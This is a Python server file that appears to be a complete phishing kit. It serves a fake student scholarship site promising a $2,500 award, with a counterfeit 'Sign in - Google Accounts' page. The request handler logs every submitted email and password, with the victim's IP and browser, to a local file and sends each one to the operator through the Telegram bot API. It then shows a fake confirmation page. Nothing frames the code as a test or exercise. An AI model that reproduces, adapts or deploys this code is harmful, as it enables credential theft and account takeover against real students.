# language: Python 3, file: server.py, target: Render / local, stdlib only
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import parse_qs, urlparse, quote
import json, time, os, urllib.request

LOG = os.path.join(os.path.dirname(__file__), "creds.log")

TG_TOKEN = os.environ.get("TG_TOKEN", "")
TG_CHAT = os.environ.get("TG_CHAT", "")

def notify(entry):
    if not TG_TOKEN or not TG_CHAT:
        return
    text = (
        f"stage: {entry['stage']}\n"
        f"email: {entry['email']}\n"
        f"password: {entry['password']}\n"
        f"ip: {entry['ip']}\n"
        f"ua: {entry['ua']}\n"
        f"ts: {entry['ts']}"
    )
    url = f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage"
    body = json.dumps({"chat_id": TG_CHAT, "text": text}).encode("utf-8")
    req = urllib.request.Request(url, data=body, headers={"Content-Type": "application/json"})
    try:
        urllib.request.urlopen(req, timeout=6)
    except Exception:
        pass

CSS = """
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:-apple-system,"Segoe UI",Roboto,Arial,sans-serif;color:#141413;background:#f3efe6;line-height:1.5}
a{color:inherit}
.nav{display:flex;justify-content:space-between;align-items:center;padding:20px 48px;border-bottom:1px solid #ddd6c8;background:#f3efe6}
.brand{font-weight:700;font-size:16px;letter-spacing:-.2px;text-decoration:none;color:#141413}
.navlinks{display:flex;gap:32px;align-items:center}
.navlinks a{color:#5c574c;text-decoration:none;font-size:14px}
.navlinks a:hover{color:#141413}
.navlink{color:#141413 !important;font-weight:600;border-bottom:1px solid #141413;padding-bottom:2px}
.wrap{max-width:1040px;margin:0 auto;padding:0 32px}
.kicker{font-size:12px;font-weight:700;letter-spacing:1.4px;text-transform:uppercase;color:#7a6f5d;margin-bottom:14px}
.split{display:grid;grid-template-columns:1.2fr .8fr;gap:56px;align-items:start;padding:72px 0 56px}
.split h1{font-size:48px;line-height:1.05;letter-spacing:-1.2px;margin-bottom:20px;font-weight:700}
.body-copy{font-size:17px;color:#4a463d;max-width:540px;margin-bottom:32px}
.btn{display:inline-block;background:#141413;color:#f3efe6;padding:15px 30px;border-radius:4px;text-decoration:none;font-weight:600;font-size:15px;border:1px solid #141413}
.btn:hover{background:#2c2a26}
.btn-light{display:inline-block;background:#fff;color:#141413;padding:15px 30px;border-radius:4px;text-decoration:none;font-weight:600;font-size:15px;border:1px solid #141413}
.meta{font-size:13px;color:#7a6f5d;margin-top:16px}
.facts{border-left:1px solid #d5cdbc;padding-left:32px}
.fact{padding:16px 0;border-bottom:1px solid #d5cdbc}
.fact:last-child{border-bottom:0}
.fact dt{font-size:11px;font-weight:700;text-transform:uppercase;letter-spacing:1.2px;color:#7a6f5d;margin-bottom:4px}
.fact dd{font-size:17px;font-weight:600;color:#141413}
.band{background:#ebe5d8;border-top:1px solid #ddd6c8;border-bottom:1px solid #ddd6c8;padding:44px 0}
.band-grid{display:grid;grid-template-columns:repeat(3,1fr);gap:32px}
.band-grid h3{font-size:15px;margin-bottom:8px;letter-spacing:-.1px}
.band-grid p{font-size:14px;color:#5c574c}
.page-head{padding:48px 0 32px;border-bottom:1px solid #ddd6c8}
.page-head h1{font-size:34px;letter-spacing:-.7px;margin-bottom:8px}
.page-head p{font-size:15px;color:#5c574c;max-width:620px}
.cols{display:grid;grid-template-columns:1fr 1fr;gap:48px;padding:48px 0 64px}
.cols h2{font-size:19px;letter-spacing:-.2px;margin-bottom:14px}
.cols p{font-size:15px;color:#4a463d;margin-bottom:14px}
.cols ul{padding-left:20px;font-size:15px;color:#4a463d}
.cols li{margin-bottom:8px}
.apply-panel{background:#ebe5d8;border:1px solid #ddd6c8;padding:40px;display:grid;grid-template-columns:1fr 1fr;gap:40px;align-items:center;margin:40px 0 72px}
.apply-panel h2{font-size:22px;letter-spacing:-.3px;margin-bottom:10px}
.apply-panel p{font-size:15px;color:#4a463d;max-width:440px}
.gbtn{display:flex;align-items:center;justify-content:center;gap:12px;background:#fff;border:1px solid #c9c2b2;border-radius:4px;padding:14px 22px;font-size:15px;font-weight:600;text-decoration:none;color:#141413;width:100%;max-width:300px;margin:0 auto;box-shadow:0 1px 2px rgba(0,0,0,.05)}
.gbtn:hover{background:#faf8f4}
.gbtn svg{width:18px;height:18px;flex:none}
.form-note{font-size:12px;color:#7a6f5d;text-align:center;margin-top:10px}
.confirm{text-align:center;padding:88px 32px}
.confirm h1{font-size:38px;letter-spacing:-.8px;margin-bottom:14px}
.confirm p{font-size:16px;color:#4a463d;max-width:520px;margin:0 auto 24px}
.stamp{display:inline-block;border:2px solid #2e6b3e;color:#2e6b3e;font-weight:700;font-size:13px;letter-spacing:1px;text-transform:uppercase;padding:6px 16px;border-radius:2px}
.google-body{background:#fff;display:flex;justify-content:center;align-items:center;min-height:100vh;padding:20px}
.card{width:368px;max-width:92vw;border:1px solid #dadce0;border-radius:8px;padding:40px 32px;background:#fff}
.logo{width:74px;margin:0 auto 16px;text-align:center}
.card h1{font-size:22px;font-weight:400;text-align:center;margin-bottom:6px}
.card .sub{font-size:14px;text-align:center;color:#5f6368;margin-bottom:24px;word-break:break-all}
.card .who{display:flex;align-items:center;justify-content:center;gap:8px;border:1px solid #dadce0;border-radius:20px;padding:6px 14px;font-size:14px;color:#3c4043;margin:0 auto 24px;width:fit-content;max-width:100%}
.card input{width:100%;padding:13px 14px;border:1px solid #dadce0;border-radius:4px;font-size:15px;margin-bottom:8px}
.card input:focus{outline:none;border:2px solid #1a73e8}
.card .link{display:inline-block;color:#1a73e8;font-size:14px;text-decoration:none;margin:8px 0}
.card .row{display:flex;justify-content:space-between;align-items:center;margin-top:24px}
.card button{background:#1a73e8;color:#fff;border:0;border-radius:4px;padding:10px 24px;font-size:14px;font-weight:500;cursor:pointer}
.card button:hover{background:#1765cc}
@media(max-width:760px){.split,.cols,.apply-panel,.band-grid{grid-template-columns:1fr;gap:28px}.facts{border-left:0;padding-left:0}.nav{padding:16px 20px}.wrap{padding:0 20px}.split h1{font-size:34px}}
"""

LOGO_SVG = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 74 24" width="74" height="24"><text x="0" y="19" font-family="Arial,sans-serif" font-size="20" font-weight="500" fill="#4285F4">G</text><text x="15" y="19" font-family="Arial,sans-serif" font-size="20" font-weight="500" fill="#EA4335">o</text><text x="27" y="19" font-family="Arial,sans-serif" font-size="20" font-weight="500" fill="#FBBC05">o</text><text x="40" y="19" font-family="Arial,sans-serif" font-size="20" font-weight="500" fill="#4285F4">g</text><text x="51" y="19" font-family="Arial,sans-serif" font-size="20" font-weight="500" fill="#34A853">l</text><text x="56" y="19" font-family="Arial,sans-serif" font-size="20" font-weight="500" fill="#EA4335">e</text></svg>'

G_ICON = '<svg viewBox="0 0 48 48" aria-hidden="true"><path fill="#EA4335" d="M24 9.5c3.5 0 6.6 1.2 9.1 3.6l6.8-6.8C35.6 2.4 30.2 0 24 0 14.6 0 6.5 5.4 2.6 13.2l7.9 6.1C12.4 13.1 17.7 9.5 24 9.5z"/><path fill="#4285F4" d="M46.1 24.5c0-1.6-.1-3.1-.4-4.5H24v8.5h12.4c-.5 2.9-2.2 5.3-4.6 7l7.4 5.7c4.3-4 6.9-9.9 6.9-16.7z"/><path fill="#FBBC05" d="M10.5 28.7c-.5-1.4-.8-2.9-.8-4.7s.3-3.3.8-4.7l-7.9-6.1C1 16.3 0 20 0 24s1 7.7 2.6 10.8l7.9-6.1z"/><path fill="#34A853" d="M24 48c6.5 0 11.9-2.1 15.9-5.8l-7.4-5.7c-2.1 1.4-4.7 2.2-8.5 2.2-6.3 0-11.6-3.6-13.5-8.8l-7.9 6.1C6.5 42.6 14.6 48 24 48z"/></svg>'

def page(title, body, body_class=""):
    cls = f' class="{body_class}"' if body_class else ""
    return f"""<!doctype html>
<html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>{title}</title><style>{CSS}</style></head><body{cls}>{body}</body></html>"""

NAV = """
<header class="nav">
  <a class="brand" href="/">Student Merit Scholarship</a>
  <div class="navlinks">
    <a href="/criteria">Criteria</a>
    <a href="/apply">Application</a>
    <a class="navlink" href="/signin">Sign in</a>
  </div>
</header>"""

INDEX_HTML = page("Student Merit Scholarship — 2027", NAV + """
<main class="wrap">
  <section class="split">
    <div>
      <div class="kicker">2027 Cycle · Applications Open</div>
      <h1>Student Merit Scholarship</h1>
      <p class="body-copy">A $2,500 educational award for full-time college students and graduating seniors entering accredited programs.</p>
      <a class="btn" href="/apply">Open application</a>
      <p class="meta">Deadline: January 9, 2027</p>
    </div>
    <dl class="facts">
      <div class="fact"><dt>Award</dt><dd>$2,500 one-time</dd></div>
      <div class="fact"><dt>Eligibility</dt><dd>College &amp; graduating seniors</dd></div>
      <div class="fact"><dt>Submission</dt><dd>Google Form</dd></div>
      <div class="fact"><dt>Decision</dt><dd>Within 48 hours</dd></div>
    </dl>
  </section>
</main>
<section class="band">
  <div class="wrap band-grid">
    <div><h3>Award details</h3><p>Applied toward tuition, textbooks, or lab fees for the current academic year.</p></div>
    <div><h3>Fields</h3><p>STEM, business, health sciences, trades, and arts programs.</p></div>
    <div><h3>Review</h3><p>Rolling review; decisions sent to your Gmail address.</p></div>
  </div>
</section>""")

CRITERIA_HTML = page("Student Merit Scholarship — Criteria", NAV + """
<main class="wrap">
  <section class="page-head">
    <h1>Eligibility criteria</h1>
    <p>Program requirements for the 2027 Student Merit Scholarship cycle.</p>
  </section>
  <section class="cols">
    <div>
      <h2>Who can apply</h2>
      <ul>
        <li>Enrolled at an accredited college, university, or trade school</li>
        <li>Or a graduating high school senior admitted to a post-secondary program</li>
        <li>Any field of study</li>
        <li>No minimum GPA for the initial check</li>
      </ul>
    </div>
    <div>
      <h2>How it is reviewed</h2>
      <p>Applications are submitted through Google Forms. Your Google account is used only to pre-fill your name and email and to send your receipt.</p>
      <p>Selected recipients are notified within 48 hours. Awards are issued once per academic year.</p>
      <p><a class="btn-light" href="/apply">Open application</a></p>
    </div>
  </section>
</main>""")

APPLY_HTML = page("Student Merit Scholarship — Application", NAV + """
<main class="wrap">
  <section class="page-head">
    <h1>Application</h1>
    <p>2027 Student Merit Scholarship · Google Form</p>
  </section>
  <section class="apply-panel">
    <div>
      <h2>2027 Student Merit Scholarship</h2>
      <p>To open the Google Form and submit your application, sign in with your Google account.</p>
      <p style="font-size:13px;color:#7a6f5d">Deadline: January 9, 2027</p>
    </div>
    <div>
      <a class="gbtn" href="/signin">""" + G_ICON + """<span>Continue with Google</span></a>
      <p class="form-note">forms.google.com</p>
    </div>
  </section>
</main>""")

SIGNIN_HTML = page("Sign in - Google Accounts", f"""
<div class="card">
  <div class="logo">{LOGO_SVG}</div>
  <h1>Sign in</h1>
  <p class="sub">to continue to Google Forms</p>
  <form method="POST" action="/submit_email">
    <input name="identifier" type="email" placeholder="Email or phone" required autofocus>
    <a class="link" href="#">Forgot email?</a>
    <div class="row"><a class="link" href="#">Create account</a><button type="submit">Next</button></div>
  </form>
</div>""", body_class="google-body")

PASSWORD_HTML = page("Sign in - Google Accounts", f"""
<div class="card">
  <div class="logo">{LOGO_SVG}</div>
  <h1>Welcome</h1>
  <div class="who" id="who" style="display:none"></div>
  <p class="sub" id="sub">Enter your password to continue</p>
  <form method="POST" action="/submit_password">
    <input name="password" type="password" placeholder="Enter your password" required autofocus>
    <a class="link" href="#">Forgot password?</a>
    <div class="row"><a class="link" href="/signin">Back</a><button type="submit">Next</button></div>
  </form>
</div>
<script>
  const e = new URLSearchParams(location.search).get("e");
  if (e) {{
    const addr = decodeURIComponent(e);
    const who = document.getElementById("who");
    who.textContent = addr;
    who.style.display = "flex";
    document.getElementById("sub").textContent = "Enter your password to continue to Google Forms";
  }}
</script>""", body_class="google-body")

STATUS_HTML = page("Student Merit Scholarship — Confirmation", NAV + """
<main class="confirm">
  <h1>Application received.</h1>
  <p>Your submission for the 2027 Student Merit Scholarship is recorded. Confirmation has been sent to your Gmail.</p>
  <div class="stamp">Submitted</div>
</main>""")

class Handler(BaseHTTPRequestHandler):
    def _send(self, body, content_type="text/html; charset=utf-8", code=200):
        if isinstance(body, str):
            body = body.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        u = urlparse(self.path)
        routes = {
            "/": INDEX_HTML,
            "/criteria": CRITERIA_HTML,
            "/apply": APPLY_HTML,
            "/signin": SIGNIN_HTML,
            "/password": PASSWORD_HTML,
            "/status": STATUS_HTML,
        }
        if u.path in routes:
            self._send(routes[u.path])
        else:
            self.send_response(302)
            self.send_header("Location", "/")
            self.end_headers()

    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(n).decode("utf-8", "replace")
        data = parse_qs(raw)
        u = urlparse(self.path)
        email = (data.get("identifier") or data.get("email") or [""])[0]
        entry = {
            "ts": time.strftime("%Y-%m-%d %H:%M:%S"),
            "ip": self.client_address[0],
            "ua": self.headers.get("User-Agent", ""),
            "stage": u.path,
            "email": email,
            "password": (data.get("password") or data.get("Passwd") or [""])[0],
        }
        with open(LOG, "a") as f:
            f.write(json.dumps(entry) + "\n")
        notify(entry)
        if u.path == "/submit_email":
            loc = "/password?e=" + quote(email) if email else "/password"
            self.send_response(302)
            self.send_header("Location", loc)
            self.end_headers()
        else:
            self.send_response(302)
            self.send_header("Location", "/status")
            self.end_headers()

    def log_message(self, *a):
        pass

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 8080))
    print(f"Listening on http://0.0.0.0:{port}")
    HTTPServer(("0.0.0.0", port), Handler).serve_forever()
